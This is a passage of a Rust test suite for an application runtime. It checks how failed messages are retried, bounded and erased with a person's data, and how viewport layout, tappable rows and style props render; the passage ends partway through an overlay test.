    assert!(store.0.messages().is_empty());
    let id = m["id"].as_str().unwrap().to_string();

    // It is not tried again by itself, and a restart keeps it.
    let mut rt = desk(&store, 10.0);
    rt.handle(100_000.0, Input::Tick);
    assert_eq!((failed(&rt).len(), state(&mut rt, 100_001.0, "Desk/b")["got"].clone()), (1, json!([])));

    // Sent again before the cause is fixed, it comes back to the list, once.
    assert_eq!(rt.send_failed(&id), Ok(1));
    assert_eq!(failed(&rt).len(), 0);
    rt.handle(100_002.0, Input::Tick);
    assert_eq!(failed(&rt).iter().map(|m| m["id"].as_str().unwrap()).collect::<Vec<_>>(), [id.as_str()]);

    // A list that cannot be saved changes nothing.
    store.1.set(true);
    assert_eq!(rt.send_failed("all").unwrap_err().0, 503);
    store.1.set(false);
    assert_eq!((failed(&rt).len(), store.0.messages().len()), (1, 0));

    call_as(&mut rt, 100_003.0, "Desk/b", "open", json!([]), who("", &[])).unwrap();
    assert_eq!(rt.send_failed("Desk.put"), Ok(1));
    // A crash before it is delivered does not lose it.
    let mut rt = desk(&store, 100_004.0);
    rt.handle(100_005.0, Input::Tick);
    assert_eq!((failed(&rt).len(), state(&mut rt, 100_006.0, "Desk/b")["got"].clone()), (0, json!(["one"])));
    assert_eq!(rt.send_failed(&id).unwrap_err().0, 404);
    assert!(!store.0 .0.borrow().data.keys().any(|k| k.starts_with("tj:failed/") || k.starts_with("tj:message/")));
}

#[test]
fn a_message_is_never_both_waiting_and_failed() {
    let store = Flaky::default();
    let mut rt = desk(&store, 0.0);
    // It fails while the list cannot be saved, so it stays in the queue and is tried again.
    *store.3.borrow_mut() = "tj:failed/".into();
    call_as(&mut rt, 1.0, "Desk/a", "send", json!(["b", "put", "one"]), who("", &[])).unwrap();
    store.3.borrow_mut().clear();
    rt.handle(2.0, Input::Tick);
    assert_eq!(rt.stats()["messages"], json!({ "waiting": 1, "failed": {} }));
    rt.handle(2000.0, Input::Tick);
    assert_eq!(rt.stats()["messages"], json!({ "waiting": 0, "failed": { "Desk.put": 1 } }));
}

#[test]
fn a_message_that_fails_after_an_await_is_listed_and_keeps_its_idempotency_key() {
    let store = Flaky::default();
    let mut rt = desk(&store, 0.0);
    let answer = |rt: &mut Runtime, now: f64, out: &[Output]| rt.handle(now, answered(fetches(out)[0], json!({ "status": 200, "headers": {}, "body": "" })));
    let mut sent = rt.handle(1.0, Input::Call { object: "Desk/a".into(), method: "send".into(), args: vec![json!("b"), json!("late"), json!("one")], reply: Some(1), call: None, caller: who("user:ana", &[]) });
    sent.extend(rt.handle(2.0, Input::Tick));
    answer(&mut rt, 3.0, &sent);
    let list = failed(&rt);
    assert_eq!((list.len(), &list[0]["partly"]), (1, &json!(true)), "{list:?}");

    // The same when the second part cannot be saved, once the store works again.
    rt.drop_failed("all").unwrap();
    call_as(&mut rt, 4.0, "Desk/b", "open", json!([]), who("", &[])).unwrap();
    let mut sent = rt.handle(5.0, Input::Call { object: "Desk/a".into(), method: "send".into(), args: vec![json!("b"), json!("late"), json!("two")], reply: Some(1), call: None, caller: who("user:ana", &[]) });
    sent.extend(rt.handle(6.0, Input::Tick));
    store.1.set(true);
    answer(&mut rt, 7.0, &sent);
    store.1.set(false);
    rt.handle(8.0, Input::Tick);
    assert_eq!((failed(&rt).len(), state(&mut rt, 9.0, "Desk/b")["got"].clone()), (1, json!([])));

    // Sent again, it asks the payment service for the same payment.
    rt.send_failed("all").unwrap();
    let out = rt.handle(10.0, Input::Tick);
    answer(&mut rt, 11.0, &out);
    let b = state(&mut rt, 12.0, "Desk/b");
    assert_eq!((failed(&rt).len(), &b["got"]), (0, &json!(["two"])));
    let keys = b["keys"].as_array().unwrap();
    assert!(keys.len() == 3 && keys[0] != keys[1] && keys[1] == keys[2], "{keys:?}");
}

#[test]
fn a_message_to_a_method_that_is_gone_waits_for_a_version_that_has_it() {
    let store = Flaky::default();
    let mut rt = desk(&store, 0.0);
    call_as(&mut rt, 1.0, "Desk/b", "open", json!([]), who("", &[])).unwrap();
    store.0 .0.borrow_mut().data.insert("tj:message/5".into(), json!({ "id": 5, "from": "Desk/a", "to": "Desk/b", "method": "put", "args": ["one"] }).to_string());
    let without = DESK.replace("this.deliver(Desk.get(to), \"put\", text)", "").replace("  put(text: string) { this.got.push(text); check(this.ready, \"ready\", \"the desk is closed\") }\n", "");
    let mut rt = Runtime::boot(compile(&without).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(2.0, 7) }).unwrap().0;
    rt.handle(3.0, Input::Tick);
    assert_eq!((failed(&rt).len(), &failed(&rt)[0]["id"]), (1, &json!("5")));
    let mut rt = desk(&store, 4.0);
    rt.send_failed("all").unwrap();
    rt.handle(5.0, Input::Tick);
    assert_eq!(state(&mut rt, 6.0, "Desk/b")["got"], json!(["one"]));
}

#[test]
fn the_list_of_failed_messages_is_bounded_and_drops_old_ones() {
    let store = Flaky::default();
    // 1,000 of one method wait already, and one of another.
    for id in 1..=1001 {
        let method = if id == 1 { "person" } else { "put" };
        let m = json!({ "message": { "id": id, "from": "Desk/a", "to": "Desk/b", "method": method, "args": ["x"] }, "error": "e", "at": 0.0 });
        store.0 .0.borrow_mut().data.insert(format!("tj:failed/{id}"), m.to_string());
    }
    store.0 .0.borrow_mut().data.insert("tj:failed/9999".into(), "not a record".into());
    let mut rt = desk(&store, 1.0);
    assert_eq!((&rt.failed_messages()["total"], failed(&rt).len()), (&json!(1001), 200));
    call_as(&mut rt, 2.0, "Desk/a", "send", json!(["b", "put", "new"]), who("", &[])).unwrap();
    let out = rt.handle(3.0, Input::Tick);
    assert_eq!(rt.stats()["messages"]["failed"], json!({ "Desk.person": 1, "Desk.put": 1000 }), "{out:?}");
    assert!(!store.0 .0.borrow().data.contains_key("tj:failed/2") && store.0 .0.borrow().data.contains_key("tj:failed/1"));

    // 30 days later the old ones go, and the log says so; the newer one has a moment left.
    let month = 30.0 * 86_400_000.0;
    let out = rt.handle(month, Input::Tick);
    assert_eq!(failed(&rt).len(), 1);
    assert!(out.iter().any(|o| matches!(o, Output::Log { message, .. } if message.contains("Desk.person was not sent again in 30 days"))));
    rt.handle(month + 10.0, Input::Tick);
    assert_eq!(failed(&rt).len(), 0);
    assert_eq!(store.0 .0.borrow().data.keys().filter(|k| k.starts_with("tj:failed/")).count(), 1, "only the damaged one, which is left alone");
}

#[test]
fn erasing_a_person_drops_the_failed_messages_that_name_them() {
    let store = Flaky::default();
    let mut rt = desk(&store, 0.0);
    // From her, about her, and about someone else.
    for (by, method, text) in [("user:ana", "put", "hi"), ("user:bo", "person", "user:ana"), ("user:bo", "person", "user:cy")] {
        call_as(&mut rt, 1.0, "Desk/a", "send", json!(["b", method, text]), who(by, &[])).unwrap();
        rt.handle(2.0, Input::Tick);
    }
    // And one still waiting for an answer when she is erased.
    let mut out = rt.handle(3.0, Input::Call { object: "Desk/a".into(), method: "send".into(), args: vec![json!("b"), json!("late"), json!("secret")], reply: Some(1), call: None, caller: who("user:ana", &[]) });
    out.extend(rt.handle(4.0, Input::Tick));
    assert_eq!(failed(&rt).len(), 3);
    let export = rt.export_subject("user:ana").unwrap();
    assert_eq!(export.as_object().unwrap().keys().filter(|k| k.starts_with("tj:failed/")).count(), 2, "{export}");

    rt.erase_subject("user:ana", None).unwrap();
    rt.handle(5.0, answered(fetches(&out)[0], json!({ "status": 200, "headers": {}, "body": "" })));
    let list = failed(&rt);
    assert_eq!((list.len(), &list[0]["caller"]), (1, &json!("user:bo")), "{list:?}");
    let data = store.0 .0.borrow().data.clone();
    assert!(!data.iter().any(|(k, v)| k.starts_with("tj:failed/") && (v.contains("user:ana") || v.contains("secret"))), "{data:?}");
}

/// The failed messages a store still holds that contain `text`.
fn messages_with(store: &Flaky, text: &str) -> Vec<String> {
    store.0 .0.borrow().data.iter().filter(|(k, v)| k.starts_with("tj:") && v.contains(text)).map(|(k, v)| format!("{k} {v}")).collect()
}

#[test]
fn erasing_a_person_reaches_a_message_sent_again_and_an_error_that_names_them() {
    let store = Flaky::default();
    let mut rt = desk(&store, 0.0);
    call_as(&mut rt, 1.0, "Desk/a", "send", json!(["b", "person", "user:ana"]), who("user:bo", &[])).unwrap();
    rt.handle(2.0, Input::Tick);
    rt.send_failed("all").unwrap();
    rt.erase_subject("user:ana", None).unwrap();
    rt.handle(3.0, Input::Tick);
    assert_eq!((failed(&rt).len(), messages_with(&store, "user:ana")), (0, vec![]));

    let src = r#"@server @read("anyone") object Job { who: string = ""
      @allow("anyone") go(w: string) { this.who = w; this.deliver(this, "run") }
      run() { throw new Error(`no card for ${this.who}`) } }"#;
    let store = Flaky::default();
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    call_as(&mut rt, 1.0, "Job/j", "go", json!(["user:ana"]), who("user:bo", &[])).unwrap();
    rt.handle(2.0, Input::Tick);
    assert!(rt.export_subject("user:ana").unwrap().to_string().contains("no card for"));
    rt.erase_subject("user:ana", None).unwrap();
    // Someone else's message stays, without the name.
    assert_eq!((failed(&rt).len(), messages_with(&store, "card for user:ana")), (1, vec![]));
    assert!(!rt.failed_messages().to_string().contains("user:ana"));
}

#[test]
fn erasing_a_person_drops_a_message_to_their_object_of_a_class_that_is_gone() {
    let store = Flaky::default();
    let opts = |now| Options { server: true, render: false, ..Options::new(now, 7) };
    let v1 = r#"@server @read("owner") object Customer { address: string = ""
      move(a: string) { throw new Error("bug") } }
    @server @read("anyone") object Shop { @allow("anyone") go(p: string, a: string) { this.deliver(Customer.get(p), "move", a) } }"#;
    let mut rt = Runtime::boot(compile(v1).unwrap(), Box::new(store.clone()), opts(0.0)).unwrap().0;
    for p in ["user:ana", "user:cy"] {
        call_as(&mut rt, 1.0, "Shop/s", "go", json!([p, format!("street of {p}")]), who("user:bo", &[])).unwrap();
        rt.handle(2.0, Input::Tick);
    }
    let v2 = r#"@server @read("owner") object Client { address: string = "" }"#;
    let mut rt = Runtime::boot(compile(v2).unwrap(), Box::new(store.clone()), opts(3.0)).unwrap().0;
    rt.erase_subject("user:ana", None).unwrap();
    assert_eq!((failed(&rt).len(), messages_with(&store, "user:ana")), (1, vec![]));
}

#[test]
fn messages_kept_for_a_legal_hold_go_when_it_ends() {
    let store = Flaky::default();
    let src = r#"@server @read("owner") @legalHold("1d") object Invoice { address: string = ""
      @allow("owner") set(a: string) { this.address = a }
      move(a: string) { throw new Error("bug") } }
    @server @read("anyone") object Shop { @allow("anyone") go(p: string, a: string) { this.deliver(Invoice.get(p), "move", a) } }"#;
    let boot = |now| Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(now, 7) }).unwrap().0;
    let mut rt = boot(1.0);
    call_as(&mut rt, 1.0, "Invoice/user:ana", "set", json!(["old street"]), who("user:ana", &[])).unwrap();
    call_as(&mut rt, 2.0, "Shop/s", "go", json!(["user:ana", "12 Elm Street"]), who("user:bo", &[])).unwrap();
    rt.handle(3.0, Input::Tick);
    assert_eq!(rt.erase_subject("user:ana", None).unwrap().held.len(), 1);
    assert_eq!(failed(&rt).len(), 1, "held with the invoice");
    // With the object in memory, and after a restart.
    let saved = store.0 .0.borrow().data.clone();
    for restart in [false, true] {
        if restart {
            store.0 .0.borrow_mut().data = saved.clone();
            rt = boot(4.0);
        }
        let day = 86_400_000.0;
        let out: Vec<Output> = (0..30).flat_map(|h| rt.handle(day + h as f64 * 3_600_000.0, Input::Tick)).collect();
        assert!(out.iter().any(|o| matches!(o, Output::Erased { forget: true, .. })));
        assert_eq!((failed(&rt).len(), messages_with(&store, "Elm Street")), (0, vec![]), "restart: {restart}");
    }
}

#[test]
fn a_failed_message_that_cannot_be_read_stops_nothing_else() {
    let store = Flaky::default();
    let src = DESK.replace("object Mine { n: number = 0 }", "object Mine { n: number = 0\n @allow(\"owner\") set() { this.n = 5 } }");
    let boot = |now| Runtime::boot(compile(&src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(now, 7) }).unwrap().0;
    let mut rt = boot(0.0);
    call_as(&mut rt, 1.0, "Mine/user:ana", "set", json!([]), who("user:ana", &[])).unwrap();
    for (by, text) in [("user:ana", "hers"), ("user:bo", "his"), ("user:bo", "other")] {
        call_as(&mut rt, 1.0, "Desk/a", "send", json!(["b", "put", text]), who(by, &[])).unwrap();
        rt.handle(2.0, Input::Tick);
    }
    let key = |text: &str| messages_with(&store, text)[0].split(' ').next().unwrap().to_string();
    let (hers, his) = (key("hers"), key("\"his\""));
    let good = store.0 .0.borrow().data[&hers].clone();
    let put = |k: &str, v: &str| store.0 .0.borrow_mut().data.insert(k.into(), v.into());
    put(&hers, "torn");
    // Damaged while the server runs, and from before it started.
    for restart in [false, true] {
        if restart {
            rt = boot(3.0);
        }
        assert!(rt.export_subject("user:zed").unwrap().to_string().contains("unreadable"));
        let (status, e) = rt.erase_subject("user:ana", None).err().unwrap();
        assert!(status == 503 && e.contains("the erasure was done") && e.contains(hers.trim_start_matches("tj:failed/")), "{e}");
        assert_eq!(state(&mut rt, 4.0, "Mine/user:ana")["n"], json!(0));
        assert_eq!((failed(&rt).len(), rt.failed_messages()["unreadable"].as_array().unwrap().len()), (2, 1));
    }
    // Restored from a backup, it is found and dropped.
    put(&hers, &good);
    rt.erase_subject("user:ana", None).unwrap();
    assert_eq!(messages_with(&store, "hers"), Vec::<String>::new());

    // The others are sent again; the damaged one is named, and can be dropped.
    put(&his, "torn");
    assert_eq!(rt.send_failed("all"), Ok(1));
    let id = his.trim_start_matches("tj:failed/");
    assert_eq!(rt.drop_failed(id), Ok(1));
    assert_eq!((store.0 .0.borrow().data.contains_key(&his), rt.failed_messages()["unreadable"].clone()), (false, json!([])));
}

#[test]
fn sending_many_again_leaves_room_for_what_the_app_sends() {
    let store = Flaky::default();
    for id in 1..=6000u64 {
        let m = json!({ "message": { "id": id, "from": "Desk/a", "to": "Desk/b", "method": format!("m{}", id % 7), "args": ["x"] }, "error": "e", "at": 0.0 });
        store.0 .0.borrow_mut().data.insert(format!("tj:failed/{id}"), m.to_string());
    }
    let mut rt = desk(&store, 1.0);
    assert_eq!(rt.send_failed("all"), Ok(5000));
    assert_eq!(rt.failed_messages()["total"], json!(1000));
    call_as(&mut rt, 2.0, "Desk/a", "send", json!(["b", "put", "new"]), who("", &[])).unwrap();
}

#[test]
fn a_new_version_lists_the_messages_that_were_part_way() {
    let store = Flaky::default();
    let mut rt = desk(&store, 0.0);
    let mut out = rt.handle(1.0, Input::Call { object: "Desk/a".into(), method: "send".into(), args: vec![json!("b"), json!("late"), json!("one")], reply: Some(1), call: None, caller: who("user:ana", &[]) });
    out.extend(rt.handle(2.0, Input::Tick));
    assert_eq!(fetches(&out).len(), 1, "it waits for an answer");
    let mut next = desk(&store, 3.0);
    next.take_over(&mut rt);
    drop(rt);
    // Saved at once.
    let next = { drop(next); desk(&store, 4.0) };
    let list = failed(&next);
    assert_eq!((list.len(), &list[0]["method"], &list[0]["partly"]), (1, &json!("late"), &json!(true)), "{list:?}");
}

#[test]
fn viewport_defaults_adaptive_switch_and_no_extra_renders() {
    let src = r##"
object Ui {
  selected: string = "a"
  draft: string = ""
  select(v: string) { this.selected = v }
  setDraft(v: string) { this.draft = v }
}
function App() {
  const s = viewport()
  const ui = Ui.get("main")
  return s.width < 768
    ? <Column id="phone" background={s.dark ? "#111827" : "#ffffff"}>
        <Text id="info">{`${s.width}x${s.height}:${s.dark}:${s.reducedMotion}:${s.textScale}`}</Text>
        <Text id="sel">{ui.selected}</Text>
        <Input id="draft" value={ui.draft} onChange={v => ui.setDraft(v)} />
      </Column>
    : <Row id="desktop" background={s.dark ? "#111827" : "#ffffff"}>
        <Text id="info">{`${s.width}x${s.height}:${s.dark}:${s.reducedMotion}:${s.textScale}`}</Text>
        <Text id="sel">{ui.selected}</Text>
        <Input id="draft" value={ui.draft} onChange={v => ui.setDraft(v)} />
      </Row>
}
"##;
    let prog = compile(src).expect("viewport app compiles");
    let (mut rt, boot_out) = Runtime::boot(prog, Box::new(MemStore::default()), Options::new(1.0, 1)).expect("boot");
    // 1. First render before any Layout input sees fixed defaults (width 0, phone shell).
    assert!(boot_out.iter().any(|o| matches!(o, Output::Patch { ops } if ops.iter().any(|op| matches!(op, tj_core::PatchOp::Create { props, .. } if props.get("id") == Some(&json!("phone")))))));
    let mut snap = rt.inspect();
    assert_eq!(snap["tree"][0]["children"][0]["props"]["text"], json!("0x0:false:false:1"));

    // Attach a counting measurer to verify measurement cache invalidation on textScale and patch-before-frames.
    let measure_calls = std::rc::Rc::new(std::cell::Cell::new(0usize));
    struct CountMeasure(std::rc::Rc<std::cell::Cell<usize>>);
    impl tj_core::ui::layout::Measure for CountMeasure {
        fn measure(&mut self, _node: u32, _max_width: Option<f32>) -> (f32, f32) {
            self.0.set(self.0.get() + 1);
            (80.0, 24.0)
        }
    }
    rt.set_measure(Box::new(CountMeasure(measure_calls.clone())));

    // Type a draft and select an item before resizing across the 768 breakpoint.
    let _ = rt.handle(2.0, Input::Ui { target: tj_core::Target::Id { id: "draft".into() }, event: "onChange".into(), value: json!("hello"), reply: None });
    let _ = rt.handle(3.0, Input::Call { object: "Ui/main".into(), method: "select".into(), args: vec![json!("b")], reply: Some(1), call: None, caller: None });

    // 2. First Layout (767x844) updates info text -> emits Patch and NO Frames.
    let out1 = rt.handle(4.0, Input::Layout { width: 767.0, height: 844.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    assert!(out1.iter().any(|o| matches!(o, Output::Patch { ops } if !ops.is_empty())), "expected Patch on size change");
    assert!(!out1.iter().any(|o| matches!(o, Output::Frames { .. })), "must not emit Frames when Patch was emitted");
    let calls_before = measure_calls.get();

    // Host sends follow-up Layout after applying Patch -> emits Frames and NO Patch (renders stays same).
    let renders_before = rt.inspect()["metrics"]["renders"].as_u64().unwrap();
    let out2 = rt.handle(5.0, Input::Layout { width: 767.0, height: 844.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    assert!(!out2.iter().any(|o| matches!(o, Output::Patch { .. })));
    assert!(out2.iter().any(|o| matches!(o, Output::Frames { frames } if !frames.is_empty())));
    assert_eq!(rt.inspect()["metrics"]["renders"].as_u64().unwrap(), renders_before);
    assert!(measure_calls.get() > calls_before);

    // 3. Crossing 767 -> 768 switches to desktop shell and keeps draft & selected item, preserving decimal textScale (1.3)!
    let out3 = rt.handle(6.0, Input::Layout { width: 768.0, height: 1024.0, rtl: false, dark: Some(true), reduced_motion: Some(true), text_scale: Some(1.3) });
    assert!(out3.iter().any(|o| matches!(o, Output::Patch { ops } if !ops.is_empty())));
    assert!(!out3.iter().any(|o| matches!(o, Output::Frames { .. })));
    let out4 = rt.handle(7.0, Input::Layout { width: 768.0, height: 1024.0, rtl: false, dark: Some(true), reduced_motion: Some(true), text_scale: Some(1.3) });
    assert!(out4.iter().any(|o| matches!(o, Output::Frames { .. })));
    snap = rt.inspect();
    assert_eq!(snap["tree"][0]["kind"], json!("Row"));
    assert_eq!(snap["tree"][0]["props"]["id"], json!("desktop"));
    assert_eq!(snap["tree"][0]["props"]["background"], json!("#111827"));
    assert_eq!(snap["tree"][0]["children"][0]["props"]["text"], json!("768x1024:true:true:1.3"));
    assert_eq!(snap["tree"][0]["children"][1]["props"]["text"], json!("b"));
    assert_eq!(snap["tree"][0]["children"][2]["props"]["value"], json!("hello"));

    // 4. Same shell without info text change (e.g. a screen that branches only on s.width < 768, resizing 768 -> 900)
    // emits Frames immediately when Patch is empty!
    let branch_only = r#"
function App() {
  return viewport().width < 768 ? <Column id="p"><Text>Phone</Text></Column> : <Row id="d"><Text>Desktop</Text></Row>
}
"#;
    let (mut brt, _) = Runtime::boot(compile(branch_only).unwrap(), Box::new(MemStore::default()), Options::new(1.0, 1)).unwrap();
    brt.set_measure(Box::new(CountMeasure(measure_calls.clone())));
    let _ = brt.handle(2.0, Input::Layout { width: 768.0, height: 800.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    let _ = brt.handle(3.0, Input::Layout { width: 768.0, height: 800.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    let resize_out = brt.handle(4.0, Input::Layout { width: 900.0, height: 800.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    assert!(!resize_out.iter().any(|o| matches!(o, Output::Patch { .. })));
    assert!(resize_out.iter().any(|o| matches!(o, Output::Frames { frames } if !frames.is_empty())), "empty diff must emit Frames immediately");

    // 5. Changing textScale invalidates measurement cache so widgets re-measure.
    let m_before = measure_calls.get();
    let _ = brt.handle(5.0, Input::Layout { width: 900.0, height: 800.0, rtl: false, dark: None, reduced_motion: None, text_scale: Some(1.5) });
    assert!(measure_calls.get() > m_before, "textScale change must invalidate layout measurement cache");

    // 6. Booking example (which never reads viewport()) must NOT render again on Layout changes!
    let booking_src = example("booking");
    let (mut bkt, _) = Runtime::boot(compile(&booking_src).unwrap(), Box::new(MemStore::default()), Options::new(1.0, 1)).unwrap();
    let booking_renders = bkt.inspect()["metrics"]["renders"].as_u64().unwrap();
    for (i, w) in [390.0f32, 768.0, 1280.0].into_iter().enumerate() {
        let out = bkt.handle(2.0 + i as f64, Input::Layout { width: w, height: 844.0, rtl: false, dark: Some(i % 2 == 1), reduced_motion: Some(true), text_scale: Some(1.25) });
        assert!(!out.iter().any(|o| matches!(o, Output::Patch { .. })));
    }
    assert_eq!(bkt.inspect()["metrics"]["renders"].as_u64().unwrap(), booking_renders);

    // 7. Server compile error & runtime error guard (both server-only and combined single-runtime mode).
    let err = compile("@server object S {\n  m(): number { return viewport().width }\n}").err().unwrap();
    assert!(err.iter().any(|d| d.message.contains("viewport() cannot be called in @server code")), "{err:?}");
    let field_err = compile("@server object S {\n  w: number = viewport().width\n}").err().unwrap();
    assert!(field_err.iter().any(|d| d.message.contains("viewport() cannot be called in @server code")), "{field_err:?}");
    let helper_src = r#"
function helper(): number { return viewport().width }
@server @read("anyone") object S {
  @allow("anyone") m(): number { return helper() }
}
function App() {
  return <Text>{`${viewport().width}`}</Text>
}
"#;
    let (mut srt, _) = Runtime::boot(compile(helper_src).unwrap(), Box::new(MemStore::default()), Options { server: true, render: false, ..Options::new(1.0, 1) }).unwrap();
    let srv_out = srt.handle(2.0, Input::Call { object: "S/main".into(), method: "m".into(), args: vec![], reply: Some(9), call: None, caller: who("user:ana", &[]) });
    let srv_err = reply(&srv_out).unwrap_err();
    assert!(srv_err.contains("only available on devices"), "{srv_err}");

    // Single-runtime CLI mode (server: true, render: true): App() can call viewport(), while S.m() still rejects it.
    let (mut crt, _) = Runtime::boot(compile(helper_src).unwrap(), Box::new(MemStore::default()), Options { server: true, render: true, ..Options::new(1.0, 1) }).unwrap();
    let _ = crt.handle(2.0, Input::Layout { width: 500.0, height: 800.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    assert_eq!(crt.inspect()["tree"][0]["props"]["text"], json!("500"));
    let csrv_out = crt.handle(3.0, Input::Call { object: "S/main".into(), method: "m".into(), args: vec![], reply: Some(10), call: None, caller: who("user:ana", &[]) });
    let csrv_err = reply(&csrv_out).unwrap_err();
    assert!(csrv_err.contains("only available on devices"), "{csrv_err}");

    // Field initializer in @server object calling viewport() via helper also fails at runtime init.
    let init_helper_src = r#"
function helper(): number { return viewport().width }
@server @read("anyone") object Bad {
  w: number = helper()
  @allow("anyone") ping(): number { return this.w }
}
"#;
    let (mut irt, _) = Runtime::boot(compile(init_helper_src).unwrap(), Box::new(MemStore::default()), Options { server: true, render: true, ..Options::new(1.0, 1) }).unwrap();
    let i_out = irt.handle(2.0, Input::Call { object: "Bad/main".into(), method: "ping".into(), args: vec![], reply: Some(11), call: None, caller: who("user:ana", &[]) });
    let i_err = reply(&i_out).unwrap_err();
    assert!(i_err.contains("only available on devices"), "{i_err}");
}

#[test]
fn tappable_rows_and_style_props_end_to_end() {
    let src = r#"
object Ui {
  rows: number = 0
  btns: number = 0
  cols: number = 0
  enabled: boolean = true
  disabled: boolean = false
  note: string = ""
  hitRow() { this.rows += 1 }
  hitBtn() { this.btns += 1 }
  hitCol() { this.cols += 1 }
  toggleEnabled() { this.enabled = !this.enabled }
  toggleDisabled() { this.disabled = !this.disabled }
  setNote(s: string) { this.note = s }
}
function App() {
  const ui = Ui.get("main")
  return <Column padding={10}>
    <Row id="row" label="Order row" disabled={ui.disabled} onPress={ui.enabled ? () => ui.hitRow() : null} paddingX={16} paddingY={8}>
      <Text id="order">Order 12</Text>
      <Button id="inner" onPress={() => ui.hitBtn()}>Cancel</Button>
    </Row>
    <Column id="tap-form" label="Row keeps label" onPress={() => ui.hitCol()}>
      <Input id="inside-tap" value={ui.note} onChange={v => ui.setNote(v)} />
    </Column>
    <Column id="plain-form" label="Email">
      <Input id="plain-input" value={ui.note} onChange={v => ui.setNote(v)} />
    </Column>
    <Row id="chips" wrap={true} gap={10} padding={8}>
      <Column id="c1" minWidth={120} maxWidth={180} opacity={0.8} shadow={2} paddingX={10} paddingY={6}><Text textAlign="center">One</Text></Column>
      <Column id="c2" minWidth={120}><Text>Two</Text></Column>
      <Column id="c3" minWidth={120}><Text>Three</Text></Column>
    </Row>
  </Column>
}
"#;
    let (mut rt, _) = Runtime::boot(compile(src).unwrap(), Box::new(MemStore::default()), Options::new(1.0, 1)).unwrap();
    struct FixedMeasure;
    impl tj_core::ui::layout::Measure for FixedMeasure {
        fn measure(&mut self, _node: u32, _max_width: Option<f32>) -> (f32, f32) {
            (60.0, 20.0)
        }
    }
    rt.set_measure(Box::new(FixedMeasure));

    // Check label preservation on tappable Column vs label transfer on plain Column.
    let snap = rt.inspect();
    let root_children = snap["tree"][0]["children"].as_array().unwrap();
    let tap_form = &root_children[1];
    assert_eq!(tap_form["props"]["label"], json!("Row keeps label"));
    assert_eq!(tap_form["children"][0]["props"].get("label"), None);
    let plain_form = &root_children[2];
    assert_eq!(plain_form["props"].get("label"), None);
    assert_eq!(plain_form["children"][0]["props"]["label"], json!("Email"));

    // Press inner Text ("Order 12") -> walks up to Row onPress; press inner Button ("Cancel") -> fires only Button.
    let o1 = rt.handle(2.0, Input::Ui { target: tj_core::Target::Text { text: "Order 12".into() }, event: "onPress".into(), value: Json::Null, reply: Some(1) });
    assert!(reply(&o1).is_ok());
    let o2 = rt.handle(3.0, Input::Ui { target: tj_core::Target::Text { text: "Cancel".into() }, event: "onPress".into(), value: Json::Null, reply: Some(2) });
    assert!(reply(&o2).is_ok());
    let o3 = rt.handle(4.0, Input::Ui { target: tj_core::Target::Id { id: "tap-form".into() }, event: "onPress".into(), value: Json::Null, reply: Some(3) });
    assert!(reply(&o3).is_ok());
    let snap_ui = rt.inspect();
    let ui_state = &snap_ui["objects"].as_array().unwrap().iter().find(|o| o["object"] == "Ui/main").unwrap()["state"];
    assert_eq!(ui_state["rows"], json!(1));
    assert_eq!(ui_state["btns"], json!(1));
    assert_eq!(ui_state["cols"], json!(1));

    // Disabling row blocks onPress and keeps handler off.
    let _ = rt.handle(5.0, Input::Call { object: "Ui/main".into(), method: "toggleDisabled".into(), args: vec![], reply: Some(4), call: None, caller: None });
    let dis_out = rt.handle(6.0, Input::Ui { target: tj_core::Target::Id { id: "row".into() }, event: "onPress".into(), value: Json::Null, reply: Some(5) });
    assert!(reply(&dis_out).unwrap_err().contains("disabled"));

    // Dynamically removing onPress emits PatchOp::Update with events: Some([]), and adding back emits ["onPress"].
    let _ = rt.handle(7.0, Input::Call { object: "Ui/main".into(), method: "toggleDisabled".into(), args: vec![], reply: Some(6), call: None, caller: None });
    let rm_out = rt.handle(8.0, Input::Call { object: "Ui/main".into(), method: "toggleEnabled".into(), args: vec![], reply: Some(7), call: None, caller: None });
    let has_empty_events = rm_out.iter().any(|o| matches!(o, Output::Patch { ops } if ops.iter().any(|op| matches!(op, tj_core::PatchOp::Update { events: Some(ev), .. } if ev.is_empty()))));
    assert!(has_empty_events, "expected empty events patch: {rm_out:?}");

    let add_out = rt.handle(9.0, Input::Call { object: "Ui/main".into(), method: "toggleEnabled".into(), args: vec![], reply: Some(8), call: None, caller: None });
    let has_press_event = add_out.iter().any(|o| matches!(o, Output::Patch { ops } if ops.iter().any(|op| matches!(op, tj_core::PatchOp::Update { events: Some(ev), .. } if ev == &vec!["onPress".to_string()]))));
    assert!(has_press_event, "expected restored onPress patch: {add_out:?}");

    // Layout at 320px width verifies Row wrap + minWidth/maxWidth + paddingX/paddingY frames.
    let lout = rt.handle(10.0, Input::Layout { width: 320.0, height: 600.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    let frames = lout.iter().find_map(|o| match o { Output::Frames { frames } => Some(frames), _ => None }).expect("frames");
    let snap2 = rt.inspect();
    let chips = &snap2["tree"][0]["children"][3];
    let c1_id = chips["children"][0]["id"].as_u64().unwrap() as u32;
    let c2_id = chips["children"][1]["id"].as_u64().unwrap() as u32;
    let c3_id = chips["children"][2]["id"].as_u64().unwrap() as u32;
    let f1 = frames.iter().find(|f| f.id == c1_id).unwrap();
    let f2 = frames.iter().find(|f| f.id == c2_id).unwrap();
    let f3 = frames.iter().find(|f| f.id == c3_id).unwrap();
    assert_eq!(f1.w, 120.0);
    assert_eq!(f1.h, 32.0); // 20 + 2*6 paddingY
    assert_eq!(f1.y, 8.0);
    assert_eq!(f2.y, 14.0); // centered vertically beside 32px-tall c1 on row 1
    assert!(f3.y >= f1.y + f1.h, "3rd chip (120w) must wrap onto next row: f1={f1:?}, f3={f3:?}");
}

#[test]
fn overlay_and_enter_transitions_end_to_end() {
    let src = r##"
object Ui {
  showSheet: boolean = false
  showBanner: boolean = false
  openSheet() { this.showSheet = true }
  closeSheet() { this.showSheet = false }
  showToast() { this.showBanner = true }
}
function App() {
  const ui = Ui.get("main")
  return <Column width="100%" height="100%" padding={16} gap={12}>
    <Text>Header</Text>
